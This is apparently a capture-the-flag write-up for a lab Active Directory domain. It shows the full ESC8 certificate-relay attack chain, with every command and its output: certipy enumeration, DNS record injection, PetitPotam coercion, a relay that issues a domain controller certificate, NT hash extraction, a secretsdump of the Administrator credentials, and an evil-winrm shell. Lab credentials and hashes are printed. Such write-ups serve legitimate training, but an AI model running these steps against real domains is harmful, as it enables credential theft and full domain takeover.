-rw-rw-rw-       1390  Thu Apr 10 04:56:48 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(8-7).crt
-rw-rw-rw-       1390  Thu Apr 10 04:56:48 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(8-9).crt
-rw-rw-rw-        924  Thu Apr 10 04:42:44 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(9).crt
-rw-rw-rw-       1390  Thu Apr 10 04:56:48 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(9-10).crt
-rw-rw-rw-       1390  Thu Apr 10 04:56:48 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(9-8).crt
-rw-rw-rw-        885  Fri Sep 13 06:50:51 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA.crt
-rw-rw-rw-        331  Fri Sep 13 11:17:59 2024 nsrev_cicada-DC-JPQ225-CA.asp
```

This directory is the Certificate Distribution Point (CDP) for the Active Directory Certificate Authority (CA) named cicada-DC-JPQ225-CA .

This is a public, network-accessible file share where the CA publishes its certificates and revocation lists so that computers and users on the domain can access them to validate the trust of other certificates.

Here's a breakdown of what you're seeing:

## Key File Types

1. .crt files (Certificates) DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA.crt : This is most likely the main public certificate for the Certificate Authority itself. You would download this to add it to your trusted CAs. The numerous other .crt files with numbers like ...(1).crt , ...(2).crt , etc., are certificates that have been issued by this CA to users, computers, or services on the network. The sheer number of them is unusual.

1. .crl files (Certificate Revocation Lists) These are critical for security. A CRL is a blacklist of certificates that the CA has revoked and should no longer be trusted. The files with a + in the name (e.g., ...CA+.crl ) are likely "Delta CRLs," which only contain the changes since the last full CRL was published. Clients check these files to ensure a certificate they are presented with hasn't been compromised.

1. .asp file (Active Server Page) nsrev_cicada-DC-JPQ225-CA.asp : This is a file for a web server, likely part of a Certificate Enrollment Web Service . ASP pages are server-side scripts. The filename "nsrev" might hint at "NetScaler Revocation" or a similar function. This is a very interesting file because web interfaces for CAs can have vulnerabilities.

So that these are public certificates and it is certificate publisher we can check for certificate vuln in this account

## Certipy-ad vulnverble template Cheking using kerbros

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ certipy-ad find -k -target DC-JPQ225.cicada.vl -dc-ip 10.129.64.220 -vulnerable -enabled
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'cicada-DC-JPQ225-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'cicada-DC-JPQ225-CA'
[*] Checking web enrollment for CA 'cicada-DC-JPQ225-CA' @ 'DC-JPQ225.cicada.vl'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20251106100344_Certipy.txt'
[*] Wrote text output to '20251106100344_Certipy.txt'
[*] Saving JSON output to '20251106100344_Certipy.json'
[*] Wrote JSON output to '20251106100344_Certipy.json'
```

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ cat 20251106100344_Certipy.txt
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Certificate Subject                 : CN=cicada-DC-JPQ225-CA, DC=cicada, DC=vl
    Certificate Serial Number           : 693C624E4E4D4DAF4779E5630AB67A0B
    Certificate Validity Start          : 2025-11-06 14:09:12+00:00
    Certificate Validity End            : 2525-11-06 14:19:12+00:00
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CICADA.VL\Administrators
      Access Rights
        ManageCa                        : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        ManageCertificates              : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        Enroll                          : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates
```

# ESC8 using kerberos relay

https://www.google.com/url?sa=t&source=web&rct=j&opi=89978449&url=https://www.hackingarticles.in/adcs-esc8-ntlm-relay-to-ad-cs-http-endpoints/&ved=2ahUKEwjjueP66d2QAxVmSWwGHSUPLKIQFnoECBwQAQ&usg=AOvVaw15ZxKxvj36RrCnEio5ASkt

https://www.thehacker.recipes/ad/movement/kerberos/relay

- The issue here is NTML relay is not posssible because ntml auth id diabled only kerbros auth allowed

The core idea is to force a machine (like a Domain Controller) to authenticate to your attacker machine. You then "relay" that authentication attempt to the Certificate Authority's web enrollment page. Because of the vulnerable ESC8 template, you can request a certificate on behalf of a privileged user (like Administrator ) and have the CA send it back to you.

Victim Machine -> Attacker Machine (Relay) -> Certificate Authority Web Page

## SMB Method

### Adding DNS record using BloodyAD

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA "10.10.16.30"
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

### Start the relay server

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ certipy-ad relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
```

### In another terminal

it will request the specif DNS record

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        VULNERABLE, PetitPotam
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

### .pfx file

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ certipy-ad relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] SMBD-Thread-2 (process_request_thread): Received connection from 10.129.64.220, attacking target http://dc-jpq225.cicada.vl
[-] Unsupported MechType 'MS KRB5 - Microsoft Kerberos 5'
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Authenticating against http://dc-jpq225.cicada.vl as / SUCCEED
[*] Requesting certificate for '\\' based on the template 'DomainController'
[*] SMBD-Thread-4 (process_request_thread): Received connection from 10.129.64.220, attacking target http://dc-jpq225.cicada.vl
[-] Unsupported MechType 'MS KRB5 - Microsoft Kerberos 5'
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: POST http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 89
[*] Retrieving certificate for request ID: 89
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certnew.cer?ReqID=89 "HTTP/1.1 200 OK"
[*] Got certificate with DNS Host Name 'DC-JPQ225.cicada.vl'
[*] Certificate object SID is 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Saving certificate and private key to 'dc-jpq225.pfx'
[*] Wrote certificate and private key to 'dc-jpq225.pfx'
[*] Exiting...
```

### Get NTML hash

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ certipy-ad auth -pfx dc-jpq225.pfx -dc-ip 10.129.64.220
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

### Dump admin hash from ntds

## Secretdump

```
 impacket-secretsdump 'cicada.vl/DC-JPQ225$'@DC-JPQ225.CICADA.VL -hashes aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3 -k -no-pass -just-dc-user administrator
```

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ impacket-secretsdump 'cicada.vl/DC-JPQ225$'@DC-JPQ225.CICADA.VL -hashes aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3 -k -no-pass -just-dc-user administrator

Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
Administrator:aes128-cts-hmac-sha1-96:926e5da4d5cd0be6e1cea21769bb35a4
Administrator:des-cbc-md5:fd2a29621f3e7604
[*] Cleaning up...
```

### Create a Ticket for administrator using nxc

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb dc-jpq225.cicada.vl -u administrator -H 85a0da53871a9d56b6cd05deda3a5e87 -k --generate-tgt administrator
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [*]  x64 (name:dc-jpq225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [+] cicada.vl\administrator:85a0da53871a9d56b6cd05deda3a5e87 (Pwn3d!)
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [+] TGT saved to: administrator.ccache
SMB         dc-jpq225.cicada.vl 445    dc-jpq225        [+] Run the following command to use the TGT: export KRB5CCNAME=administrator.ccache.ccache

┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ export KRB5CCNAME=administrator.ccache
```

## Login as administrator

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ evil-winrm -i DC-JPQ225.CICADA.VL -r cicada.vl

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS Microsoft.PowerShell.Core\FileSystem::\\dc-jpq225\profiles$\Administrator\Documents> whoami
cicada\administrator
```

Summary:

-

AD enumeration, CertEnroll abuse, Kerberos ticket generation and administrator shell to PWD!.
